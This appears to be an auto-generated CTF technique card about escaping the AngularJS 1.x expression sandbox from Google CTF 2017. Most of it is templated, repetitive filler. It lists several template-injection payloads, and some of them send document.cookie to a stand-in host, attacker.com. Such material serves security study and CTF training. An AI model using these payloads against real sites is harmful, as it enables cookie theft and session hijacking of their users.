# CTF Web - Client-Side Attacks - AngularJS 1.x Sandbox Escape via charAt/trim Override (Google CTF 2017)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D0193B902BAEA677`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#angularjs-1x-sandbox-escape-via-charattrim-override-google-ctf-2017
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

AngularJS versions before 1.6 sandbox expressions to prevent arbitrary JavaScript execution in {{ }} bindings. The sandbox relies on charAt to validate identifiers character by character. Override charAt with trim on String.prototype to bypass the check, then use $eval to execute arbitrary JS.

## Concept

Apply the documented AngularJS 1.x Sandbox Escape via charAt/trim Override (Google CTF 2017) technique when a challenge shows the same pattern.

## Objective

Apply the documented AngularJS 1.x Sandbox Escape via charAt/trim Override (Google CTF 2017) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- AngularJS versions before 1.6 sandbox expressions to prevent arbitrary JavaScript execution in {{ }} bindings. The sandbox relies on charAt to validate identifiers character by cha
- AngularJS 1.x Sandbox Escape via charAt/trim Override (Google CTF 2017)

## Tools

strings

## Phases

### analysis: Recognize AngularJS 1.x Sandbox Escape via charAt/trim Override (Google CTF 2017)

AngularJS versions before 1.6 sandbox expressions to prevent arbitrary JavaScript execution in {{ }} bindings. The sandbox relies on charAt to validate identifiers character by character. Override charAt with trim on String.prototype to bypass the check, then use $eval to execute arbitrary JS.

### exploitation: AngularJS 1.x Sandbox Escape via charAt/trim Override (Google CTF 2017)

Apply the documented angularjs 1.x sandbox escape via charat/trim override (google ctf 2017) technique with challenge-specific parameters and inspect the result.

**Expected:** {{a=toString().constructor.prototype;a.charAt=a.trim;$eval('a,window.location="http://attacker.com/"+document.cookie,a')}}

### analysis: AngularJS 1.x Sandbox Escape via charAt/trim Override (Google CTF 2017) (implementation 2)

Apply the documented angularjs 1.x sandbox escape via charat/trim override (google ctf 2017) technique with challenge-specific parameters and inspect the result.

**Expected:** {{x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x=alert(1)')}}

{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//')}}

{{constructor.constructor('return window.location="http://attacker.com/"+document.cookie')()}}

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#angularjs-1x-sandbox-escape-via-charattrim-override-google-ctf-2017

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
